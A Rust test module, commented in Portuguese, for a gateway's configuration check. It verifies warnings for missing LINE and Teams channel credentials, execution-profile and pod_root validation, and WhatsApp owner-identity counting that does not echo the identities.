    fn mensagens_de_line(cfg: &AppConfig) -> Vec<String> {
        achados_de(cfg, "channels.ln")
            .into_iter()
            .map(|f| f.message)
            .collect()
    }

    /// A checagem generica procura `bot_token`/`access_token`/`app_token`; os
    /// campos do LINE sao outros dois. Sem `validate_line`, um canal LINE sem
    /// nenhuma credencial saia do `config check` limpo.
    #[test]
    fn line_sem_token_nem_segredo_avisa_dos_dois() {
        let msgs = mensagens_de_line(&cfg_line(Some(true), serde_json::json!({})));
        assert!(
            msgs.iter().any(|m| m.contains("channel_access_token")),
            "esperava aviso de channel_access_token: {msgs:?}"
        );
        assert!(
            msgs.iter().any(|m| m.contains("channel_secret")),
            "esperava aviso de channel_secret: {msgs:?}"
        );
    }

    /// O aviso do segredo diz a consequencia certa: o canal e **recusado**
    /// (#1051), nao apenas pulado, e a razao e que sem ele um POST forjado e
    /// indistinguivel de um real.
    #[test]
    fn o_aviso_do_channel_secret_diz_que_o_canal_e_recusado() {
        let msgs = mensagens_de_line(&cfg_line(
            Some(true),
            serde_json::json!({"channel_access_token": "tok"}),
        ));
        assert_eq!(msgs.len(), 1, "so o segredo deveria faltar: {msgs:?}");
        assert!(
            msgs[0].contains("REFUSED") && msgs[0].contains("forged"),
            "o aviso tem de explicar o que se perde: {}",
            msgs[0]
        );
    }

    #[test]
    fn line_completo_nao_avisa() {
        let msgs = mensagens_de_line(&cfg_line(
            Some(true),
            serde_json::json!({
                "channel_access_token": "tok",
                "channel_secret": "seg",
            }),
        ));
        assert!(
            msgs.is_empty(),
            "canal completo nao deveria gerar achado: {msgs:?}"
        );
    }

    /// Espaco em branco conta como ausente — a mesma regra que
    /// `LineChannel::new` e `verify_signature` usam (#1059). Se o check
    /// aceitasse `"   "`, ele diria "ok" para exatamente a config que o boot
    /// recusa.
    #[test]
    fn line_com_segredo_em_branco_conta_como_ausente() {
        let msgs = mensagens_de_line(&cfg_line(
            Some(true),
            serde_json::json!({"channel_access_token": "tok", "channel_secret": "   "}),
        ));
        assert!(
            msgs.iter().any(|m| m.contains("channel_secret")),
            "segredo em branco deveria avisar: {msgs:?}"
        );
    }

    #[test]
    fn line_desabilitado_nao_avisa() {
        let msgs = mensagens_de_line(&cfg_line(Some(false), serde_json::json!({})));
        assert!(
            msgs.is_empty(),
            "canal desabilitado nao deveria gerar achado: {msgs:?}"
        );
    }
    // ─── #1050: as tres credenciais do canal Microsoft Teams ──────────────

    fn cfg_teams(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "tm".into(),
            crate::model::ChannelConfig {
                channel_type: "teams".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

    fn mensagens_de_teams(cfg: &AppConfig) -> Vec<String> {
        achados_de(cfg, "channels.tm")
            .into_iter()
            .map(|f| f.message)
            .collect()
    }

    #[test]
    fn teams_sem_credencial_nenhuma_avisa_das_tres() {
        let msgs = mensagens_de_teams(&cfg_teams(Some(true), serde_json::json!({})));
        for campo in ["app_id", "app_secret", "tenant_id"] {
            assert!(
                msgs.iter().any(|m| m.contains(campo)),
                "esperava aviso de {campo}: {msgs:?}"
            );
        }
    }

    /// O `app_id` parece burocratico e e o que sustenta a autenticacao: sem
    /// ele o token de qualquer outro bot do Bot Framework passaria. O aviso
    /// tem de dizer isso, senao o operador o trata como um id qualquer.
    #[test]
    fn o_aviso_do_app_id_explica_o_token_de_outro_bot() {
        let msgs = mensagens_de_teams(&cfg_teams(
            Some(true),
            serde_json::json!({"app_secret": "s", "tenant_id": "t"}),
        ));
        assert_eq!(msgs.len(), 1, "so o app_id deveria faltar: {msgs:?}");
        assert!(
            msgs[0].contains("REFUSED") && msgs[0].contains("other Bot Framework bot"),
            "o aviso tem de explicar o que se perde: {}",
            msgs[0]
        );
    }

    #[test]
    fn teams_completo_nao_avisa() {
        let msgs = mensagens_de_teams(&cfg_teams(
            Some(true),
            serde_json::json!({"app_id": "a", "app_secret": "s", "tenant_id": "t"}),
        ));
        assert!(
            msgs.is_empty(),
            "canal completo nao deveria avisar: {msgs:?}"
        );
    }

    #[test]
    fn teams_com_app_id_em_branco_conta_como_ausente() {
        let msgs = mensagens_de_teams(&cfg_teams(
            Some(true),
            serde_json::json!({"app_id": "   ", "app_secret": "s", "tenant_id": "t"}),
        ));
        assert!(
            msgs.iter().any(|m| m.contains("app_id")),
            "app_id em branco deveria avisar: {msgs:?}"
        );
    }

    #[test]
    fn teams_desabilitado_nao_avisa() {
        let msgs = mensagens_de_teams(&cfg_teams(Some(false), serde_json::json!({})));
        assert!(msgs.is_empty(), "canal desabilitado nao avisa: {msgs:?}");
    }

    // ── ADR 0024 / #1329: secao `execution` ───────────────────────────────

    use crate::execution::{ExecutionConfig, ExecutionProfile, PROFILE_ENV, ProfileSource};
    use crate::model::ChannelConfig;

    fn execucao(profile: Option<ExecutionProfile>, pod_root: Option<&str>) -> ExecutionConfig {
        ExecutionConfig::new(profile, pod_root.map(PathBuf::from))
    }

    /// Um `pod_root` absoluto na forma nativa: `/workspace` nao tem letra de
    /// drive e no Windows e relativo, o que acrescentaria o aviso de "not an
    /// absolute path" aos testes que so querem o aviso de perfil (#1762).
    const POD_ROOT_ABSOLUTO: &str = if cfg!(windows) {
        r"C:\workspace"
    } else {
        "/workspace"
    };

    fn canal_linked_com_owners(owners: serde_json::Value) -> HashMap<String, ChannelConfig> {
        let mut settings = HashMap::new();
        settings.insert("owners".to_string(), owners);
        HashMap::from([(
            "whatsapp_linked".to_string(),
            ChannelConfig {
                channel_type: "whatsapp_linked".to_string(),
                enabled: Some(true),
                settings,
            },
        )])
    }

    /// Env invalida e Error — o mesmo valor derruba `ConfigLoader::load`, e
    /// o check tem de dizer isso antes do boot, nomeando a env.
    #[test]
    fn execution_env_invalida_e_error() {
        let err = "pod".parse::<ExecutionProfile>().expect_err("invalido");
        let achados = validate_execution(&execucao(None, None), &Err(err), &HashMap::new());
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Error);
        assert_eq!(achados[0].field, "execution.profile");
        assert!(
            achados[0].message.contains(PROFILE_ENV),
            "{}",
            achados[0].message
        );
        assert!(
            achados[0].message.contains("\"pod\""),
            "{}",
            achados[0].message
        );

        // O gemeo: env valida ou ausente nao produz achado nenhum.
        for env in [Ok(None), Ok(Some(ExecutionProfile::IsolatedPod))] {
            let achados = validate_execution(&execucao(None, None), &env, &HashMap::new());
            assert!(achados.is_empty(), "{achados:?}");
        }
    }

    /// `pod_root` declarado com perfil `standard` e Warning: nao faz nada.
    #[test]
    fn execution_pod_root_em_standard_avisa() {
        let achados = validate_execution(
            &execucao(None, Some(POD_ROOT_ABSOLUTO)),
            &Ok(None),
            &HashMap::new(),
        );
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Warning);
        assert_eq!(achados[0].field, "execution.pod_root");
        assert!(
            achados[0].message.contains("isolated-pod"),
            "{}",
            achados[0].message
        );

        // O gemeo: em isolated-pod (por arquivo ou por env) o mesmo pod_root
        // absoluto e limpo.
        let por_arquivo = validate_execution(
            &execucao(Some(ExecutionProfile::IsolatedPod), Some(POD_ROOT_ABSOLUTO)),
            &Ok(None),
            &HashMap::new(),
        );
        assert!(por_arquivo.is_empty(), "{por_arquivo:?}");
        let por_env = validate_execution(
            &execucao(None, Some(POD_ROOT_ABSOLUTO)),
            &Ok(Some(ExecutionProfile::IsolatedPod)),
            &HashMap::new(),
        );
        assert!(por_env.is_empty(), "{por_env:?}");
    }

    /// A env vence o arquivo tambem no check: arquivo `isolated-pod` +
    /// env `standard` => o pod_root avisa como em standard.
    #[test]
    fn execution_env_standard_vence_arquivo_isolated_pod() {
        let achados = validate_execution(
            &execucao(Some(ExecutionProfile::IsolatedPod), Some(POD_ROOT_ABSOLUTO)),
            &Ok(Some(ExecutionProfile::Standard)),
            &HashMap::new(),
        );
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].field, "execution.pod_root");
        assert!(
            achados[0].message.contains("`standard`"),
            "{}",
            achados[0].message
        );
    }

    #[test]
    fn execution_pod_root_relativo_avisa() {
        let achados = validate_execution(
            &execucao(Some(ExecutionProfile::IsolatedPod), Some("workspace")),
            &Ok(None),
            &HashMap::new(),
        );
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Warning);
        assert_eq!(achados[0].field, "execution.pod_root");
        assert!(
            achados[0].message.contains("absolute"),
            "{}",
            achados[0].message
        );
    }

    /// `owners` preenchido em `standard` e Warning; em `isolated-pod` nao.
    /// A mensagem traz a contagem, nunca as identidades.
    #[test]
    fn execution_owners_em_standard_avisa_sem_ecoar_identidades() {
        let canais = canal_linked_com_owners(serde_json::json!(["5511999998888", "abc@lid"]));
        let achados = validate_execution(&execucao(None, None), &Ok(None), &canais);
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Warning);
        assert_eq!(achados[0].field, "channels.whatsapp_linked.owners");
        assert!(
            achados[0].message.contains("2 identities"),
            "{}",
            achados[0].message
        );
        assert!(
            achados[0].message.contains("isolated-pod"),
            "{}",
            achados[0].message
        );
        assert!(
            !achados[0].message.contains("5511999998888"),
            "{}",
            achados[0].message
        );
        assert!(
            !achados[0].message.contains("abc@lid"),
            "{}",
            achados[0].message
        );

        // Gemeos: isolated-pod com os mesmos owners e limpo; owners vazio em
        // standard tambem; outro tipo de canal com `owners` nao e deste check.
        let limpo = validate_execution(
            &execucao(Some(ExecutionProfile::IsolatedPod), None),
            &Ok(None),
            &canais,
        );
        assert!(limpo.is_empty(), "{limpo:?}");
        let vazio = validate_execution(
            &execucao(None, None),
            &Ok(None),
            &canal_linked_com_owners(serde_json::json!([])),
        );
        assert!(vazio.is_empty(), "{vazio:?}");
        let mut outro = canal_linked_com_owners(serde_json::json!(["1"]));
        if let Some(ch) = outro.get_mut("whatsapp_linked") {
            ch.channel_type = "whatsapp".to_string();
        }
        let outro_tipo = validate_execution(&execucao(None, None), &Ok(None), &outro);
        assert!(outro_tipo.is_empty(), "{outro_tipo:?}");
    }

    /// O caminho de producao com a env injetada: `validate_com_env` e
    /// `summarise_com_env` recebem o que `run_check` leu UMA vez. Nenhum
    /// valor invalido entra em `GARRAIA_EXECUTION_PROFILE` de verdade neste
    /// binario (review C7): `validate` e `load` sao lidos sem lock por outros
    /// testes, e um Error/Err em transito os derrubaria. A leitura real da
    /// env e provada em `execution::tests::perfil_do_env_le_o_ambiente_de_verdade`
    /// (valores validos) e pelo smoke da CLI, num subprocesso.
    #[test]
    fn validate_e_summarise_usam_a_env_injetada() {
        let invalida: PerfilDaEnv = Err("not-a-profile"
            .parse::<ExecutionProfile>()
            .expect_err("invalido"));
        let erros: Vec<_> =
            validate_com_env(&AppConfig::default(), &invalida, &BindDaEnv::default())
                .into_iter()
                .filter(|f| f.field == "execution.profile")
                .collect();
        assert_eq!(erros.len(), 1, "{erros:?}");
        assert_eq!(erros[0].severity, Severity::Error);
        assert!(
            erros[0].message.contains(PROFILE_ENV),
            "{}",
            erros[0].message
        );
        assert!(!erros[0].message.contains("standard em silencio"));
        // Com env invalida o sumario mostra o que o arquivo diz.
        let sumario_invalido = summarise_com_env(&AppConfig::default(), 0, &invalida);
        assert_eq!(sumario_invalido.execution_profile, "standard");
        assert_eq!(sumario_invalido.execution_profile_source, "default");

        let env: PerfilDaEnv = Ok(Some(ExecutionProfile::IsolatedPod));
        let limpo: Vec<_> = validate_com_env(&AppConfig::default(), &env, &BindDaEnv::default())
            .into_iter()
            .filter(|f| f.field == "execution.profile")
            .collect();
        assert!(limpo.is_empty(), "{limpo:?}");
        let sumario_env = summarise_com_env(&AppConfig::default(), 0, &env);
        assert_eq!(sumario_env.execution_profile, "isolated-pod");
        assert_eq!(sumario_env.execution_profile_source, "env");

        let sumario_default = summarise_com_env(&AppConfig::default(), 0, &Ok(None));
        assert_eq!(sumario_default.execution_profile, "standard");
        assert_eq!(sumario_default.execution_profile_source, "default");
    }

    /// Sem env, o sumario reflete o arquivo (e a origem `file`).
    #[test]
    fn summarise_reporta_perfil_do_arquivo() {
        let config = AppConfig {
            execution: execucao(Some(ExecutionProfile::IsolatedPod), None),
            ..AppConfig::default()
        };
        let sumario = summarise_com_env(&config, 0, &Ok(None));
        assert_eq!(sumario.execution_profile, "isolated-pod");
        assert_eq!(
            sumario.execution_profile_source,
            ProfileSource::File.as_str()
        );
    }

    /// Valor invalido de `execution.profile` no ARQUIVO (marcado por
    /// `load_para_o_check`) e o mesmo Error que a env invalida — nomeando o
    /// valor e dizendo que o gateway nao sobe (review C10).
    #[test]
    fn execution_perfil_invalido_no_arquivo_e_error() {
        let dir = temp_dir("check-perfil-invalido-no-arquivo");
        fs::create_dir_all(&dir).expect("failed to create temp dir");
        fs::write(
            dir.join("config.yml"),
            "execution:\n  profile: isolated_pod\n",
        )
        .expect("failed to write config");
        let loader = ConfigLoader::with_dir(&dir);
        let config = loader.load_para_o_check().expect("o check carrega");

        let achados = validate_execution(&config.execution, &Ok(None), &HashMap::new());
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Error);
        assert_eq!(achados[0].field, "execution.profile");
        assert!(
            achados[0].message.contains("\"isolated_pod\""),
            "{}",
            achados[0].message
        );
        assert!(
            achados[0].message.contains("config file"),
            "{}",
            achados[0].message
        );

        // O pipeline inteiro: `run_check` tem o Error e o sumario mostra o
        // default (o arquivo, sem o valor recusado, nao declara perfil).
        // HOST/PORT de um teste vizinho nao entram (#1261): run_check le a env.
        let check = com_bind_env(None, None, || run_check(&loader, &config));
        assert!(check.has_errors(), "{:?}", check.findings);
        assert!(
            check
                .findings
                .iter()
                .any(|f| f.field == "execution.profile" && f.severity == Severity::Error)
        );
        let _ = fs::remove_dir_all(dir);
    }

    /// A contagem de `owners` conta o que o gateway conta: strings nao vazias
    /// apos trim. Um inteiro YAML sem aspas, `""` e `"  "` nao sao donos em
    /// lugar nenhum — e o check nao pode dizer que sao (review C3/F-5).
    #[test]
    fn execution_owners_conta_so_strings_nao_vazias() {
        let canais = canal_linked_com_owners(serde_json::json!([
            "",
            "   ",
            5511999998888_u64,
            true,
            serde_json::Value::Null,
            "5511999998888"
        ]));
        let achados = validate_execution(&execucao(None, None), &Ok(None), &canais);
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert!(
            achados[0].message.contains("1 identity"),
            "{}",
            achados[0].message
        );

        // So lixo: zero donos, nenhum aviso.
        let so_lixo = canal_linked_com_owners(serde_json::json!(["", 42, null]));
        let achados = validate_execution(&execucao(None, None), &Ok(None), &so_lixo);
        assert!(achados.is_empty(), "{achados:?}");
    }

    /// F-4 da auditoria: `<digitos>@s.whatsapp.net` em `owners`/`allow` nunca
    /// casa com um remetente (o canal compara digitos), e o check avisa —
    /// com a contagem, nunca a identidade — em qualquer perfil.
    #[test]
    fn identidade_em_forma_de_jid_de_numero_avisa_sem_ecoar() {
        let mut settings = HashMap::new();
        settings.insert(
            "owners".to_string(),
            serde_json::json!(["5521977776666@s.whatsapp.net", "5521977776666"]),
        );
        settings.insert(
            "allow".to_string(),
            serde_json::json!([" 5531966665555@S.WHATSAPP.NET ", "abc@lid"]),
        );
        let canais = HashMap::from([(
            "whatsapp_linked".to_string(),
            ChannelConfig {
                channel_type: "whatsapp_linked".to_string(),
                enabled: Some(true),
                settings,
            },
        )]);
        let config = AppConfig {
            channels: canais.clone(),
            execution: execucao(Some(ExecutionProfile::IsolatedPod), None),
            ..AppConfig::default()
        };
        let avisos: Vec<_> = validate(&config)
            .into_iter()
            .filter(|f| f.message.contains("@s.whatsapp.net"))
            .collect();
        assert_eq!(avisos.len(), 2, "{avisos:?}");
        for aviso in &avisos {
            assert_eq!(aviso.severity, Severity::Warning);
            assert!(
                aviso.field == "channels.whatsapp_linked.owners"
                    || aviso.field == "channels.whatsapp_linked.allow",
                "{}",
                aviso.field
            );
            assert!(aviso.message.contains("1 entry"), "{}", aviso.message);
            assert!(
                !aviso.message.contains("5521977776666")
                    && !aviso.message.contains("5531966665555"),
                "identidade vazou: {}",
                aviso.message
            );
        }

        // Gemeo: digitos e `@lid` nao avisam; outro tipo de canal tambem nao.
        let mut limpo = canais.clone();
        if let Some(ch) = limpo.get_mut("whatsapp_linked") {
            ch.settings.insert(
                "owners".to_string(),
                serde_json::json!(["5521977776666", "abc@lid"]),
            );
            ch.settings.remove("allow");
        }
        let mut findings = Vec::new();
        validate_whatsapp_linked_identidades(&limpo, &mut findings, &|f, campo, msg| {
            f.push(Finding {
                severity: Severity::Warning,
                field: campo.to_owned(),
                message: msg,
            })
        });
        assert!(findings.is_empty(), "{findings:?}");

        let mut outro = canais;
        if let Some(ch) = outro.get_mut("whatsapp_linked") {
            ch.channel_type = "whatsapp".to_string();
        }
        let mut findings = Vec::new();
        validate_whatsapp_linked_identidades(&outro, &mut findings, &|f, campo, msg| {
            f.push(Finding {
                severity: Severity::Warning,
                field: campo.to_owned(),
                message: msg,
            })
        });
        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn execution_profile_env_e_conhecida_pelo_check() {
        assert!(
            KNOWN_GARRAIA_ENV_VARS.contains(&PROFILE_ENV),
            "{PROFILE_ENV} precisa estar em KNOWN_GARRAIA_ENV_VARS ou fica invisivel ao check"
        );
    }
}
